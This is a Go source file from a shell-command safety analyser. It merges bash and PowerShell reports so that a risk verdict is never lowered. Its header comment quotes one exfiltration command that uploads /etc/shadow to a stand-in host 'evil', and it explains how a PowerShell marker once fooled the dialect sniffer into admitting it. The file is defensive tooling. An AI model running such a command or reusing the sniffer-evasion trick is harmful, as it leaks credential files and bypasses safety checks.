package analysis

import (
	"slices"

	"github.com/v0lka/flowsh/engine"
)

// ===========================================================================
// --lang auto: the least upper bound of the dialect reports (Finding 106)
// ===========================================================================
//
// The sniffer may choose the presentation of a report, never its bound. A
// PowerShell marker in bash text (`$null; curl -T /etc/shadow http://evil`)
// made the sniffer pick posh, whose analysis of the same text — `curl` as an
// alias of Invoke-WebRequest with `-T` as -TransferEncoding — was covered but
// weaker: a bare NetEgress with no read and no pair, so the bash re-analysis
// never ran and an exfiltration was admitted. When both dialects cover the
// input, the verdict is therefore the join of the two reports: every effect
// either dialect reports, either's ⊤/conservative flag, and the score
// recomputed over the union — never lower than either single-dialect score.

// LubReports returns the least upper bound of two reports of the same input
// analysed under different dialects. The first report keeps the presentation
// (lang, input, root, resolution view, command count); the effects, why
// traces, notes, destructive findings and command calls of both are merged;
// the ⊤/conservative flags and the reason are those of whichever report
// degraded; and the score is recomputed over the union with each report's
// grade and destructiveness joined in, so it can only rise.
func LubReports(a, b *Report) *Report {
	if a == nil {
		return b
	}
	if b == nil {
		return a
	}
	out := *a
	effects := make([]engine.Effect, 0, len(a.Effects)+len(b.Effects))
	effects = append(effects, a.Effects...)
	effects = append(effects, b.Effects...)
	out.Effects = normalizeEffects(effects)
	out.Top = a.Top || b.Top
	out.Conservative = a.Conservative || b.Conservative
	out.Reason = a.Reason
	if out.Reason == "" {
		out.Reason = b.Reason
	}
	out.Why = append(slices.Clone(a.Why), b.Why...)
	out.Notes = mergeNotes(a.Notes, b.Notes)
	out.Destructive = normalizeDestructive(append(slices.Clone(a.Destructive), b.Destructive...))
	out.CommandCalls = mergeCommandCalls(a.CommandCalls, b.CommandCalls)
	out.Score = engine.ScoreEffects(out.Effects, reportTokens(a, b)...)
	out.Score.Destructiveness = out.Score.Destructiveness.Join(a.Score.Destructiveness).Join(b.Score.Destructiveness)
	out.Score.Grade = out.Score.Grade.Join(a.Score.Grade).Join(b.Score.Grade)
	out.Destructiveness = engine.ComputeDestructiveness(out.Effects).
		Join(a.Destructiveness).Join(b.Destructiveness)
	out.Score.Destructiveness = out.Score.Destructiveness.Join(out.Destructiveness)
	if len(out.Effects) > 0 {
		out.Canonical = buildCanonical(out.Effects, out.CommandCalls)
	} else {
		out.Canonical = nil
	}
	return &out
}

// mergeCommandCalls concatenates two command-call lists, dropping a call the
// first list already carries verbatim (the why traces of the two dialects are
// both kept: each cites its own effect).
func mergeCommandCalls(a, b []CommandCall) []CommandCall {
	out := slices.Clone(a)
	for _, c := range b {
		dup := false
		for _, x := range out {
			if x.Invoked == c.Invoked && x.Resolved == c.Resolved && slices.Equal(x.Args, c.Args) && slices.Equal(x.Redirs, c.Redirs) {
				dup = true
				break
			}
		}
		if !dup {
			out = append(out, c)
		}
	}
	return out
}

// reportTokens collects the command names both reports resolved, for the
// score's token-aware dimensions (the same names bashTokens/psTokens feed
// the single-dialect scores).
func reportTokens(reps ...*Report) []string {
	var out []string
	for _, r := range reps {
		if r == nil {
			continue
		}
		for _, c := range r.CommandCalls {
			for _, n := range []string{c.Invoked, c.Resolved} {
				if n != "" && !slices.Contains(out, n) {
					out = append(out, n)
				}
			}
		}
	}
	slices.Sort(out)
	return out
}
